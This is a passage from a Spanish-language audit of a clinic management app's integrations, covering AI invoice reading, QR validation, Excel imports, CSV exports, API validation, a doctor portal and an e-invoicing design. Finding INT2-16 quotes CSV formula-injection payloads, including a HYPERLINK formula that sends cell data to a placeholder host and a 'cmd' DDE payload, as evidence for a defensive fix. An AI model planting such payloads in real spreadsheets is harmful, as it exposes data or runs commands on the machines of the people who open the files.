| Descripción | El servidor recibe un PDF ya hecho y solo controla que empiece con `%PDF-` y pese menos de 2,5 MB. No sabe si corresponde a ese médico ni a ese período, ni si la semana está cerrada. Se puede enviar la liquidación de una semana abierta, que después cambia. El PDF enviado no se guarda (solo su huella), así que no se puede volver a ver qué recibió el médico. Con la clave común encendida, cualquiera con la clave puede enviar. |
| Evidencia concreta | `mail1.txt` M6: PDF con el texto "LIQUIDACION DE OTRO MEDICO" y período inventado → `200 {"ok":true,"to":"dr.a@prueba.invalid"}`. M8: `clave común → 200 enviado · usuario registrado: clave común`. |
| Archivo y ubicación | `server.js:534-536`, `544-551`; `app.html:1938-1941` |
| Pasos para reproducir | `node mail1.js` (M6, M8). |
| Resultado esperado | El servidor arma (o al menos guarda) el documento a partir de un cierre identificado, y solo envía períodos cerrados. |
| Resultado observado | Envía lo que reciba. |
| Impacto operativo | Un error de pantalla o una versión vieja de la app en un celular puede mandar el PDF de un médico a otro. Dos envíos de la misma semana pueden tener importes distintos. |
| Impacto económico | Disputas con médicos; es además el punto de partida de la factura (ver diseño). |
| Solución propuesta | Corto plazo: guardar el PDF enviado como archivo, enlazado al registro. Mediano: enviar solo desde un cierre; el servidor genera el detalle desde el cierre guardado. |
| Complejidad (horas) | 3 (guardar PDF); 12-16 (documento desde el cierre) |
| Verificación de la corrección | Enviar una semana abierta → rechazo; cada envío tiene su PDF recuperable. |
| Estado vs auditoría anterior | Sigue (INT-10 d) |

### INT2-11 — Lectura de facturas con IA: cualquier perfil gasta, no hay registro de uso ni aviso de que la foto sale a un tercero

| Campo | Valor |
|---|---|
| Identificador | INT2-11 |
| Agente | Integraciones (10) |
| Módulo | Lectura de facturas (`/api/factura/leer`) |
| Tipo | Vulnerabilidad confirmada (permiso) y recomendación de mejora |
| Gravedad | P2 medio |
| Probabilidad | Media |
| Descripción | Qué sale: la foto (reducida a 2.000 píxeles) o el PDF completo, más las instrucciones, hacia Anthropic, con la clave `ANTHROPIC_API_KEY` del servidor y el modelo `claude-opus-5-5` (se cambia con `FACTURA_MODELO`). Si una factura trae el nombre de un paciente (lentes o prótesis a nombre de alguien), ese dato sale. No hay aviso en pantalla ni decisión escrita. Permisos: el servidor no revisa el perfil; circulantes y "solo lectura" pueden usarla. Registro: solo una línea en la consola de Render; nada en la base (quién, cuándo, costo). Fallos: todo error se convierte en "no se pudo" y se pasa al QR; la librería reintenta 2 veces y espera hasta 120 segundos por intento (hasta unos 6 minutos), mientras la pantalla dice "medio minuto". Validación: el servidor devuelve lo que diga la IA sin revisar (fecha imposible, total negativo); la pantalla sí escapa el texto y exige que el detalle sume el total, y nada se guarda sin revisión humana (bien). El archivo se sube dos veces (al leer y al guardar). **Costo estimado, no medido:** con unos 3.000-6.000 símbolos de entrada y 1.000-3.000 de salida, a US$ 4 y US$ 20 por millón, da US$ 0,03 a 0,08 por factura. Con `claude-haiku-5-5` (US$ 0,10 y 0,50) sería unas 40 veces menos; habría que medir si lee igual de bien. |
| Evidencia concreta | `ia1.txt` I1: `pedido recibido: {"modelo":"claude-opus-5-5","max_tokens":8000,"partes":["image:image/jpeg:4016 b64","text"]}`; `¿quedó registro en la base? 0`. I5: `circ2 → 200`, `dirv → 200`, `circ → 200`. I4: la respuesta con `fecha 2099-13-45`, `total -5` vuelve con 200. I2: error 529 → `502 … pedidos hechos a la IA: 3`. I7: respuesta cortada → `502 {"error":"ia"}`. |
| Archivo y ubicación | `server.js:175-228`, `559-569`; `app.html:2018-2029`, `2049-2050` (segunda subida) |
| Pasos para reproducir | `node ia1.js`. |
| Resultado esperado | Solo Administración. Un renglón por lectura (usuario, modelo, símbolos, costo, resultado). Tope de espera de 45-60 s. Aviso "la foto se envía a un servicio externo". |
| Resultado observado | Ninguno de esos controles. |
| Impacto operativo | No se puede saber cuánto se gasta ni quién lee; esperas largas sin explicación. |
| Impacto económico | Bajo por factura. El tope actual (40 lecturas cada 15 minutos por IP) permite hasta unos US$ 300 por día en el peor caso con el modelo por defecto. |
| Solución propuesta | Exigir permiso `admin`; tabla o historial `ia` con usuario, modelo, símbolos y resultado; `maxRetries: 1` y `timeout: 45e3`; validar en el servidor fecha y montos de la respuesta; aviso en pantalla y regla de no subir facturas con datos de pacientes; reutilizar el archivo ya subido; medir Haiku contra Opus con 20 facturas autorizadas. |
| Complejidad (horas) | 5-7 |
| Verificación de la corrección | `ia1.js`: circ2 y dirv → 403; un registro por lectura; I4 → campos inválidos vaciados. |
| Estado vs auditoría anterior | Sigue (INT-11) |

### INT2-12 — El QR de ARCA se acepta sin validar emisor, receptor, CAE ni tipo

| Campo | Valor |
|---|---|
| Identificador | INT2-12 |
| Agente | Integraciones (10) |
| Módulo | Lectura de facturas (QR) |
| Tipo | Error comprobado |
| Gravedad | P2 medio |
| Probabilidad | Media |
| Descripción | `qrAfip` toma cualquier dirección que contenga `/fe/qr/?p=`, sin mirar el dominio. No valida el dígito verificador del CUIT, no compara el receptor con el CUIT de la clínica, acepta importe negativo y fecha imposible, y convierte tipos desconocidos en "Factura" sin letra. No guarda el CAE (código de autorización de ARCA) ni el CUIT del receptor, que son los datos que permitirían constatar el comprobante y conciliar con "Mis Comprobantes". La letra E se lee pero el formulario la descarta. |
| Evidencia concreta | `qr2.txt`: `cuit_digito_malo … cuitOk=false` (igual lo devuelve), `receptor_otro_cuit` aceptado, `dominio_falso` aceptado, `importe_negativo total:-5`, `fecha_invalida 2026-13-45`, `recibo_A_tipo4 → "tipo":"Factura","letra":""`; `¿el resultado conserva CAE o CUIT del receptor? false`. |
| Archivo y ubicación | `app.html:883-888` (`qrAfip`), `909-929` (`facLlenar`) |
| Pasos para reproducir | `node qr2.js`. |
| Resultado esperado | Aviso si el receptor no es la clínica, si el CUIT es inválido o si el tipo no se reconoce. CAE guardado en la factura. |
| Resultado observado | Sin avisos; CAE descartado. |
| Impacto operativo | Se puede cargar como propia una factura emitida a otro CUIT (por ejemplo, a nombre de un médico). |
| Impacto económico | Crédito fiscal mal tomado; sin CAE no hay conciliación automática con ARCA. |
| Solución propuesta | Guardar `cae`, `cuitRec` y `tipoCmp` en `imp`; avisar si `cuitRec` ≠ CUIT de la clínica (dato de configuración que hoy no existe); validar CUIT, fecha e importe; mapear o rechazar tipos desconocidos. |
| Complejidad (horas) | 3-4 |
| Verificación de la corrección | `qr2.js`: los casos inválidos devuelven aviso; el resultado conserva el CAE. |
| Estado vs auditoría anterior | Sigue (INT-12) |

### INT2-13 — Importar el mismo Excel de caja desde dos celulares duplica los movimientos

| Campo | Valor |
|---|---|
| Identificador | INT2-13 |
| Agente | Integraciones (10) |
| Módulo | Caja › Importar |
| Tipo | Error comprobado |
| Gravedad | P1 alto |
| Probabilidad | Media |
| Descripción | El control de "ya está cargado" se hace en cada navegador contra lo que ese navegador ya vio. Cada fila se guarda con un identificador al azar. Si dos dispositivos importan el mismo archivo antes de sincronizarse (o uno está sin señal), los dos cargan todo. El servidor no tiene forma de saber que es lo mismo. |
| Evidencia concreta | `imp2.txt` C: `A dup: false,false,false · B dup: false,false,false`; `A: Se cargaron 3`; `B (sin señal): Se cargaron 3`; en la base: `egr Bar Prueba Dos 7000 ×2`, `mcobro Dr. Prueba Inexistente Dos 30000 ×2`, `egr Frio Prueba Dos SRL 95000 ×2`. |
| Archivo y ubicación | `app.html:2375` (`impClave`), `2413-2415` (`impok`), `289` (`newId`) |
| Pasos para reproducir | `node imp2.js` (bloque C). |
| Resultado esperado | Cada fila queda una vez. |
| Resultado observado | Cada fila queda dos veces; el pago del médico se le acredita dos veces. |
| Impacto operativo | Caja inflada y cuenta del médico con un pago de más; hay que encontrarlo y anularlo a mano. |
| Impacto económico | Directo: en el ejemplo, $ 30.000 de deuda de un médico desaparecen de su cuenta. |
| Solución propuesta | Identificador fijo por fila: `imp-` + huella del contenido del archivo + número de fila, escrito con la operación "crear si no existe" (ya existe en el servidor: `server.js:499-502`). Guardar un registro de la importación (archivo, huella, quién, cuántas filas). |
| Complejidad (horas) | 3-5 |
| Verificación de la corrección | `imp2.js` C: todas las filas `×1`. |
| Estado vs auditoría anterior | Sigue (INT-02) |

### INT2-14 — La importación descarta en silencio un movimiento legítimo igual a otro, y acepta médicos que no existen

| Campo | Valor |
|---|---|
| Identificador | INT2-14 |
| Agente | Integraciones (10) |
| Módulo | Caja › Importar |
| Tipo | Error comprobado |
| Gravedad | P1 alto |
| Probabilidad | Media-alta (dos gastos chicos iguales el mismo día son comunes) |
| Descripción | La clave para detectar repetidos es tipo + fecha + monto + persona. No incluye concepto, medio de pago ni número de fila. Dos filas iguales del mismo archivo aparecen las dos "para cargar" en la vista previa, pero al cargar la segunda se saltea sin decir cuál. Además, una fila de "Cobros a médicos" con un nombre que no existe crea una cuenta nueva con ese texto. |
| Evidencia concreta | `imp2.txt` A: vista previa `2 egr Bar Prueba 5000 dup:false`, `3 egr Bar Prueba 5000 dup:false` … → `aviso: Se cargaron 3 movimiento(s)` → en la base `egr Bar Prueba 5000 ×1`; `mcobro Dr. Prueba Inexistente 20000 ×1` (médico inexistente aceptado). |
| Archivo y ubicación | `app.html:2375`, `2414`, `2369` (`meds.find(...)\|\|t("quien")`) |
| Pasos para reproducir | `node imp2.js` (bloque A). |
| Resultado esperado | Se cargan las 4, o la vista previa marca la fila 3 como "posible repetido" y pide decidir. Médico no encontrado: error en la fila. |
| Resultado observado | Se cargan 3 sin explicación; el médico inexistente se crea. |
| Impacto operativo | La caja no coincide con la planilla; se busca la diferencia a mano. Cuentas de médicos partidas. |
| Impacto económico | Gastos sin registrar ($ 5.000 en el ejemplo); cobros acreditados a una cuenta fantasma. |
| Solución propuesta | Con el identificador por fila de INT2-13, la coincidencia por contenido pasa a ser solo una advertencia con casilla "cargar igual". Informar al final qué filas se saltearon. Médico inexistente = error. |
| Complejidad (horas) | 2-3 (junto con INT2-13) |
| Verificación de la corrección | `imp2.js` A: 4 filas cargadas o aviso explícito; médico inexistente con error. |
| Estado vs auditoría anterior | Sigue (INT-03) |

### INT2-15 — La planilla que exporta Caja no vuelve a entrar igual: pierde centavos, convierte dólares en pesos y se duplica

| Campo | Valor |
|---|---|
| Identificador | INT2-15 |
| Agente | Integraciones (10) |
| Módulo | Caja › Bajar a Excel / Importar |
| Tipo | Error comprobado |
| Gravedad | P2 medio |
| Probabilidad | Media (la propia app sugiere usar esa planilla como modelo) |
| Descripción | El CSV de caja redondea los pesos a enteros. Un movimiento en dólares sale con las columnas Pesos y Dólares llenas; al reimportar, la app lo toma como un movimiento **en pesos** y pierde el dato en dólares. Como el monto cambió (centavos) o cambió la moneda, el control de repetidos no lo reconoce: lo ofrece para cargar de nuevo. Los dólares y la cotización salen con punto decimal (`1000.33`), no con coma. |
| Evidencia concreta | `imp2.txt` D: original `monto 1234.56` → CSV `"1235"`; original `usd 1000.33, tc 1455.5` → CSV `"1455980";"1000.33";"1455.5"`. Reimportar ese CSV con los originales en la base: `2 egr monto 1235 usd undefined … dup:false`, `3 egr monto 1455980 usd undefined tc undefined … dup:false`. Archivo: `evidencias/integraciones/caja-2026-11.csv`. |
| Archivo y ubicación | `app.html:2474-2476` (`cajacsv`: `Math.round(...)`), `2361-2362` (`enUsd` solo si no hay pesos), `2375` |
| Pasos para reproducir | `node imp2.js` (bloque D). |
| Resultado esperado | Exportar e importar de nuevo no cambia nada: mismos montos con centavos, misma moneda, todo marcado como repetido. |
| Resultado observado | Dos movimientos listos para duplicarse, uno con la moneda cambiada. |
| Impacto operativo | Quien corrija la planilla exportada y la reimporte duplica la caja del mes. La planilla que va a los contadores no tiene centavos. |
| Impacto económico | Diferencias de centavos en cada renglón; salidas en dólares registradas como pesos. |
| Solución propuesta | Exportar con dos decimales y coma; si hay cotización, tratar la fila como dólares; incluir en el CSV una columna con el identificador del movimiento y usarla para reconocer repetidos. |
| Complejidad (horas) | 3-4 |
| Verificación de la corrección | Bloque D: las dos filas con `dup:true`, y el CSV con `1234,56`. |
| Estado vs auditoría anterior | Nuevo |

### INT2-16 — Los CSV que exporta la app no neutralizan fórmulas y Facturas sale con punto decimal

| Campo | Valor |
|---|---|
| Identificador | INT2-16 |
| Agente | Integraciones (10) |
| Módulo | Exportaciones CSV (caja, facturas, liquidación, stock, códigos de médicos) |
| Tipo | Vulnerabilidad confirmada (en el contenido del archivo; no se abrió en Excel) |
| Gravedad | P2 medio |
| Probabilidad | Baja para un ataque; media para un error de formato |
| Descripción | Las cinco exportaciones encierran cada celda entre comillas, pero no anteponen nada a los textos que empiezan con `=`, `+`, `-` o `@`. Excel los interpreta como fórmulas. Los textos vienen de campos libres (proveedor, concepto, nota, paciente) y de la importación. El archivo de liquidación sale hacia los contadores y el de códigos lleva las claves de acceso de los médicos. Además, "Bajar facturas a Excel" escribe los importes con punto decimal: en un Excel configurado para Argentina, `12.5` se puede leer como fecha (12 de mayo) y `10.33` como texto. La exportación de stock sí usa coma (bien). |
| Evidencia concreta | `caja-2026-11.csv`: `"+5491100000000";"=HYPERLINK(""http://sitio.invalid/?d=""&A2;""Ver comprobante"")";…;"@SUM(1+1)"`. `imp2.txt` E: `"05/11/26";"=cmd\|' /C calc'!A0";…;"10.33";…;"2.17";…;"12.5";"0";"12.5"`. |
| Archivo y ubicación | `app.html:2012-2017` (`faccsv`), `2474-2476` (`cajacsv`), `1977-1981` (`liqcsv`), `2438-2442` (`balcsv`), `1908` |
| Pasos para reproducir | `node imp2.js` (bloques D y E). |
| Resultado esperado | Textos que empiezan con `= + - @` salen con un apóstrofo delante; números con coma decimal. |
| Resultado observado | Fórmulas intactas; decimales con punto en Facturas. |
| Impacto operativo | Un nombre de proveedor malicioso (o pegado por error desde otra planilla) puede sacar datos de la planilla del contador o mostrar un enlace engañoso. Importes mal leídos en la planilla de facturas. |
| Impacto económico | Bajo a medio; errores de carga contable por importes leídos como fecha. |
| Solución propuesta | Una sola función de exportación para todos los CSV: antepone `'` a los textos peligrosos y formatea números con coma. Fechas con año de cuatro dígitos. |
| Complejidad (horas) | 2-3 |
| Verificación de la corrección | Repetir D y E: las celdas empiezan con `'=`; importes `10,33`. Abrir en Excel real. |
| Estado vs auditoría anterior | Nuevo |

### INT2-17 — API propia: sin versión ni contrato; el servidor todavía acepta datos sin sentido y referencias rotas

| Campo | Valor |
|---|---|
| Identificador | INT2-17 |
| Agente | Integraciones (10) |
| Módulo | API (`/api/write`, `/api/docs`) |
| Tipo | Error comprobado |
| Gravedad | P1 alto |
| Probabilidad | Media |
| Descripción | Avances reales: candado de escritura, "crear si no existe", reenvío idéntico sin efecto, 409 al reemplazar o al pisar un cambio ajeno (`prev`), anulación irreversible, número de orden de compra dado por el servidor, historial con usuario, IP y valor anterior, errores 400/413 claros. Lo que falta: (a) la validación por tipo viene **apagada** (solo anota) y cubre 13 tipos; no revisa `cierre`, `prov`, `xubio`, `mficha` ni tipos inventados; (b) aun en modo rechazar no controla referencias: pago a una factura inexistente, cobro de un médico inexistente, producto inexistente; (c) no hay unicidad de negocio: dos facturas iguales, dos proveedores con el mismo CUIT, **dos cierres vivos de la misma semana**; (d) `update` crea un registro a medias si el id no existe y permite cambiar importes de un registro anulado; (e) no hay número de versión de la API ni del esquema: un celular con una versión vieja de la app sigue escribiendo con el formato viejo y nadie lo detecta; (f) un lote con una operación mala falla entero (el cliente lo resuelve reenviando de a uno); (g) la hora (`ts`) de cada registro la pone el celular. |
| Evidencia concreta | `api2.txt`: `tipo inventado → 200 sin aviso`, `pago a factura inexistente → 200 sin aviso`, `cierre sin datos → 200`, `proveedor sin CUIT válido → 200`; `dos proveedores con el mismo CUIT → 200`; `dos cierres vivos de la misma semana → 200 · vivos: 2`; `update sobre un id que no existe → 200`; `¿trae versión de API o de esquema? false`. `modo2.txt` (`VALIDACION=rechazar`): `pago a factura inexistente → 200`, `factura con CUIT de 3 dígitos y total que no suma → 200`, `cobro de médico inexistente → 200`. |
| Archivo y ubicación | `validar.js:16-30`, `45`; `server.js:445-512`; `permisos.js:21-32` |
| Pasos para reproducir | `node api2.js`; `node modo2.js`. |
| Resultado esperado | Rechazo con motivo por campo; referencias existentes; una sola factura por proveedor + tipo + número; un solo cierre vivo por período; versión declarada. |
| Resultado observado | Se guarda. |
| Impacto operativo | Cualquier integración que lea estos datos (Xubio hoy, ARCA mañana) hereda la basura. Dos cierres del mismo período pueden duplicar ajustes (lo debe confirmar el agente financiero). |
| Impacto económico | Alto cuando estos datos alimenten comprobantes fiscales. |
| Solución propuesta | Pasar a `VALIDACION=rechazar` tras revisar los avisos acumulados; agregar reglas de `cierre`, `prov`, `mficha` y lista cerrada de tipos; control de referencias (`pago.fac`, `xubio.fac`); ids determinísticos para lo que debe ser único (`cierre-<tipo>-<período>`, `prov-<cuit>`) con "crear si no existe"; `update` exige que el registro exista; campo `v` (versión de esquema) en cada escritura y rechazo de clientes viejos; sello de hora del servidor. |
| Complejidad (horas) | 12-16 |
| Verificación de la corrección | `api2.js` y `modo2.js`: los casos anteriores devuelven 400 o 409. |
| Estado vs auditoría anterior | Sigue (INT-05, INT-06; parcial) |

### INT2-18 — Identificadores: médicos y productos siguen sin id propio; el padrón de proveedores quedó a mitad de camino

| Campo | Valor |
|---|---|
| Identificador | INT2-18 |
| Agente | Integraciones (10) |
| Módulo | Datos maestros |
| Tipo | Riesgo potencial (con partes comprobadas) |
| Gravedad | P1 alto |
| Probabilidad | Alta |
| Descripción | **Médicos:** se identifican por el texto del nombre en cada cirugía, cargo, cobro, ficha, cierre y acceso al portal (la tabla `medicos` tiene el nombre como clave). Las uniones de nombres son registros aparte. El CUIT está en la ficha como un renglón más, no como dato del médico. **Proveedores:** el padrón nuevo (`t:"prov"`) guarda nombre, CUIT y alias, pero las facturas, pagos y órdenes siguen guardando el **nombre**; no guardan el id del padrón, la condición frente al IVA ni el id de Xubio; admite CUIT repetido y la lista base sigue fija en el código. **Productos:** catálogo fijo en el código con número; un ingreso con un producto inexistente se acepta. **Registros:** ids generados en el celular con hora y azar; sirven, pero no hay ids determinísticos donde hace falta unicidad. |
| Evidencia concreta | `api2.txt`: `'Dr. Prueba A' y 'DR PRUEBA A ' son dos cuentas → 200`; `producto inexistente (prod 999999) → 200`; `dos proveedores con el mismo CUIT → 200`. Código: `server.js:67-68` (`medicos (nombre text PRIMARY KEY`), `app.html:875-876` (`provFicha` por nombre), `1970-1974` (cierre con totales por nombre). |
| Archivo y ubicación | `server.js:67-68`, `757-759`; `app.html:557`, `867-876`, `1356`; `permisos.js:31` |
| Pasos para reproducir | `node api2.js` (bloque Identificadores). |
| Resultado esperado | Cada médico y cada proveedor con un id estable; los movimientos guardan el id además del nombre. |
| Resultado observado | Texto. |
| Impacto operativo | Renombrar o unir un médico cambia a quién pertenece un cierre viejo. No se puede emitir un comprobante "al médico X" con certeza de CUIT. |
| Impacto económico | Alto a mediano plazo: es el principal trabajo previo a la facturación. |
| Solución propuesta | Padrón de médicos (`t:"med"`) con id, nombre, CUIT validado, condición frente al IVA, mail y alias; cirugías, cargos, cobros y cierres nuevos guardan `medId`. Proveedores: facturas y pagos nuevos guardan `provId`; un solo proveedor por CUIT; agregar condición frente al IVA e id de Xubio. Migración: tabla de equivalencias nombre → id que Juan confirma; los registros viejos no se reescriben. |
| Complejidad (horas) | 16-24 |
| Verificación de la corrección | Reporte "movimientos nuevos sin `medId` o `provId`" = 0. |
| Estado vs auditoría anterior | Sigue (INT-07, parcial) |

### INT2-19 — Portal del médico: recibe el registro interno completo y puede cargar un CUIT inválido sin aprobación

| Campo | Valor |
|---|---|
| Identificador | INT2-19 |
| Agente | Integraciones (10) |
| Módulo | Portal del médico (`/medico`, `/m/api/*`) |
| Tipo | Riesgo potencial (con partes comprobadas) |
| Gravedad | P2 medio |
| Probabilidad | Media |
| Descripción | Lo bueno: el médico solo recibe sus cirugías, cargos, pagos y ficha; no puede escribir cobros ni la ficha de otro; el resto de la API le contesta 401; el mail que carga queda en espera de aprobación. Lo que falta: (a) no hay un "contrato" de qué campos se le entregan: recibe el registro tal cual está guardado, con notas internas, quién cargó, costos de los insumos y la marca de facturación de cada pago (`fact:"B"` = "No facturado"); (b) puede escribir cualquier `campo` de su ficha (hasta 20 letras) y un **CUIT con dígito inválido**; a diferencia del mail, el CUIT no requiere aprobación y es el dato con el que se le facturaría; (c) no recibe los cierres: ve la cuenta "viva", que puede no coincidir con el PDF que se le envió; (d) no hay versión del contrato. |
| Evidencia concreta | `portal2.txt`: `campos internos que viajan en su cirugía: t,esp,mod,pac,por,modP,nota,fecha,items,estado,cirujano · en su pago: t,med,por,fact,nota,fecha,medio,monto`; `¿recibe cierres o constancia de mails? false`; `CUIT inválido en su ficha: 200 · campo inventado: 200 · ficha de otro médico: 400 · un cobro: 400`; guardado `{"c":"cuit","v":"20-00000000-0"}`. |
| Archivo y ubicación | `server.js:752-764` (entrega `data` completo), `766-790` (escritura: `campo` libre en 778) |
| Pasos para reproducir | `node portal2.js` (con la base `a2_int_r` levantada). |
| Resultado esperado | Lista explícita de campos por tipo; campos de ficha permitidos en una lista; CUIT validado y aprobado por Administración antes de usarse. |
| Resultado observado | Registro completo; CUIT sin control. |
| Impacto operativo | El médico ve notas internas y la clasificación "no facturado" de sus pagos. Un CUIT mal cargado terminaría en una factura a nombre de otro contribuyente. |
| Impacto económico | Riesgo fiscal y de confianza; bajo hoy, alto cuando exista facturación. |
| Solución propuesta | Proyección por tipo en `/m/api/docs`; lista cerrada de `campo` (`mail`, `mat`, `cuit`, `tmed`, `tesp`, `seg`); validar CUIT en el servidor; misma regla de aprobación que el mail; entregar al médico los cierres y las liquidaciones enviadas como documentos fijos. |
| Complejidad (horas) | 5-7 |
| Verificación de la corrección | `portal2.js`: sin `nota`, `por` ni `fact`; CUIT inválido → 400. |
| Estado vs auditoría anterior | Nuevo |

### INT2-20 — Facturación electrónica (ARCA): falta la estructura; el "cierre" no alcanza como base de una factura

| Campo | Valor |
|---|---|
| Identificador | INT2-20 |
| Agente | Integraciones (10) |
| Módulo | Facturación (módulo pendiente) |
| Tipo | Funcionalidad pendiente |
| Gravedad | P1 alto |
| Probabilidad | Alta |
| Descripción | No existe la entidad "comprobante emitido". El cobro al médico solo guarda `fact: "A"` o `"B"`, que significa "Facturado" o "No facturado", no la letra. El cierre nuevo (`t:"cierre"`) guarda: tipo, período, un total por médico **identificado por nombre**, un total por cirugía y los ajustes. No guarda: desglose (módulo, tiempo excedido, insumos), neto e IVA por alícuota, CUIT ni condición frente al IVA del médico en ese momento, número propio, ni estado. Se puede "reabrir" (se anula y se crea otro) y pueden existir dos vivos del mismo período (INT2-17). El detalle se recalcula en el navegador cada vez. Tampoco hay configuración del emisor (CUIT de la clínica, puntos de venta), ni vínculo cobro ↔ factura, ni renglón mensual de IVA. |
| Evidencia concreta | `app.html:1970-1974` (contenido del cierre: `{t:"cierre",tipo,per,tot,c,n,aj,fecha}`); `app.html` `FACT_AB={A:"Facturado (A)",B:"No facturado (B)"}`; `FICHA` incluye `["cuit","CUIT (para facturarle)"]`; búsqueda sin resultados de `wsfe`, `CAE` (salvo el QR) en `server.js`. `api2.txt`: dos cierres vivos del mismo período aceptados. |
| Archivo y ubicación | `app.html:1094-1110`, `1970-1974`; `server.js` (sin rutas de facturación) |
| Pasos para reproducir | No aplica. |
| Resultado esperado | Ver la sección "Diseño propuesto de facturación". |
| Resultado observado | No existe. |
| Impacto operativo | Las facturas a médicos se hacen fuera de la app y no se concilian con los cobros ni con los cierres. |
| Impacto económico | Riesgo fiscal (cobros sin comprobante trazable) y trabajo doble de Administración y contadores. |
| Solución propuesta | Ver "Diseño propuesto" y "Qué conviene cambiar ahora". |
| Complejidad (horas) | Base previa 45-65 h; emisión por Xubio 40-60 h o directa por ARCA 80-120 h |
| Verificación de la corrección | Emisión en homologación con CAE; el reintento no duplica; conciliación cobro ↔ comprobante al 100 %. |
| Estado vs auditoría anterior | Sigue (INT-08, parcial) |

### INT2-21 — Las integraciones no tienen pruebas automáticas ni un mecanismo común de salida

| Campo | Valor |
|---|---|
| Identificador | INT2-21 |
| Agente | Integraciones (10) |
| Módulo | Pruebas y arquitectura de integraciones |
| Tipo | Recomendación de mejora |
| Gravedad | P3 bajo |
| Probabilidad | Alta |
| Descripción | La batería `pruebas/` no tiene ninguna prueba de Xubio ni de Treelan, y la de mail solo llega hasta "sin configurar". Cada integración (Xubio, mail, IA, Treelan) resuelve por su cuenta tiempos de espera, reintentos, registro y límites, cada una distinto. Lo bueno: las cuatro admiten redirigir la dirección por variable de entorno (`XUBIO_URL`, `TREELAN_URL`, `SMTP_HOST`, `ANTHROPIC_BASE_URL`), así que se pueden probar con simulados; y **no encontré secretos en los registros** (busqué las claves de prueba en el log del servidor y en las evidencias: cero apariciones; los mensajes de error no incluyen claves ni tokens). |
| Evidencia concreta | `grep -rn -i "xubio\|treelan" pruebas/` → sin resultados. Búsqueda de `SECRETOXUBIO`, `CLAVETREELAN`, `CLAVESMTP`, `CLAVEIA` en `/tmp/audit2/srv-4110.log` y en `evidencias/integraciones/` → sin resultados. |
| Archivo y ubicación | `pruebas/` (ausencia); `xubio.js`, `treelan.js`, `server.js:189-218`, `175` |
| Pasos para reproducir | `grep -rn -i xubio pruebas/` |
| Resultado esperado | Simulados dentro de `pruebas/` y una tabla única de "salidas" (bandeja de salida) con estado, intentos y resultado. |
| Resultado observado | Sin pruebas; cuatro mecanismos distintos. |
| Impacto operativo | Cada cambio en `xubio.js` se prueba contra la cuenta real o no se prueba. |
| Impacto económico | Indirecto. |
| Solución propuesta | Adoptar `AUDITORIA/scripts/integraciones/simulados.js` y los seis scripts como base de `pruebas/integraciones/`; tabla `salidas` (ver diseño) usada primero por mail y Xubio. |
| Complejidad (horas) | 6-8 (pruebas) + 10-14 (bandeja de salida) |
| Verificación de la corrección | CI corre los escenarios de duplicado, corte y permisos. |
| Estado vs auditoría anterior | Nuevo |

## Respuestas directas a las preguntas del encargo

**Xubio**
- ¿La dirección está fija? No: `XUBIO_URL` permite apuntar a otra parte. Se pudo simular.
- Idempotencia: falla en cuatro casos (INT2-01). El segundo toque **después** de terminado el primero sí se frena (409).
- Token vencido: bien. Con `invalid_token` pide uno nuevo y reintenta una vez (`xubio1.txt` X6). Claves mal: mensaje claro, sin mostrar la clave.
- Proveedor inexistente: lo crea. Duplicado por CUIT: usa el primero sin avisar. No se puede crear: mensaje claro con instrucciones (INT2-05).
- Factura sin datos fiscales: bien, rechaza con la lista de lo que falta y no llama a Xubio.
- Nota de crédito: sale con tipo 3 y montos positivos. Es la convención habitual de un sistema contable, pero **no la pude confirmar contra Xubio real**.
- Factura en dólares: sale en pesos con cotización 1 (INT2-03).
- Percepciones: sin los códigos configurados, bloquea con mensaje claro. Configuradas, salen como renglones de percepción separados (`modo2.txt`). Todas las de Ingresos Brutos van a un solo código.
- Anulada después de enviada: Xubio no se entera (INT2-04).
- Permisos: cualquiera (INT2-02). Registro: queda `t:"xubio"` con factura, número, id de Xubio, total y hora, pero el autor es falseable y el historial queda sin usuario.
- Secretos en registros: no aparecen.
- Clave común: con ella encendida el envío queda a nombre de quien diga el navegador; apagada, pasa lo mismo, porque el servidor nunca usa el usuario de la sesión.

**Treelan**
- Hoy: entra con usuario y clave, lee 120 días de agenda (mes anterior a dos meses adelante), una vez por día desde las 6, con reintento por hora, y con el botón de Dirección. Está **activo** si `TREELAN_USER` y `TREELAN_PASS` están cargadas en Render (están declaradas en `render.yaml`; no puedo ver si tienen valor).
- Datos: quirófano, hora, cirujano, texto de la cirugía, color y anestesia. Ver INT2-06 e INT2-07.

**Mail**: contrato `{med, periodo, texto, pdf en base64}`; sin reintentos automáticos; duplica; registro parcial; destinatario equivocado posible (INT2-08 a INT2-10).

**API propia y sincronización**: el sondeo cada 5 segundos con `since` funciona y ya no pierde registros (INT-01 corregido). Cada perfil recibe solo lo suyo y, si cambia el perfil, relee todo. Falta versión, contrato y unicidad (INT2-17, INT2-18).

## Diseño propuesto de facturación electrónica

### A quién le factura la clínica y qué decisiones faltan
La clínica factura a **médicos** (módulos de quirófano, tiempo excedido e insumos fuera del módulo). Antes de programar hay que cerrar con los contadores:
1. Condición de la clínica frente al IVA y qué letra corresponde a cada médico (si la clínica es Responsable Inscripto: A para inscriptos y monotributistas, B para exentos y consumidores finales).
2. Si se factura por semana, por mes o por cobro.
3. Qué alícuota lleva cada concepto (módulo, insumos, medicamentos) y cómo se resuelve el IVA de plástica (pendiente FIN-06) y el renglón mensual de IVA (FIN-15).
4. Qué pasa con los cobros hoy marcados "No facturado (B)". La app no debería ofrecer esa marca como estado normal de un cobro; la decisión es de Dirección y de los contadores, y tiene riesgo fiscal.
5. Emitir **a través de Xubio** o **directo contra ARCA**.

### Camino recomendado: emitir a través de Xubio (a confirmar)
Los contadores ya usan Xubio y la app ya tiene la conexión. Xubio emite factura electrónica con CAE y lleva la numeración y el libro de IVA ventas. Ventajas: un solo lugar con la numeración, sin certificado de ARCA que custodiar en Render, menos código (estimo 40-60 h contra 80-120 h). Condiciones que hay que probar en la cuenta de prueba **antes** de decidir: que la API devuelva CAE, número y vencimiento; que acepte comprobante asociado en notas de crédito; que informe la condición frente al IVA del receptor; y qué hace ante un `externalId` repetido. Si alguna falla, ir directo a ARCA (servicio WSFEv1: pedir CAE con `FECAESolicitar`, consultar con `FECompUltimoAutorizado` y `FECompConsultar`, autenticación WSAA con certificado).

### Datos y estructura que faltan hoy
| Falta | Para qué | Dónde está hoy |
|---|---|---|
| Padrón de médicos con id, CUIT validado y condición frente al IVA | Receptor del comprobante (ARCA exige la condición del receptor) | Nombre en texto; CUIT como renglón de ficha, sin aprobar (INT2-18, INT2-19) |
| Datos del emisor: CUIT de la clínica, condición, puntos de venta por tipo | Encabezado y numeración | No existe |
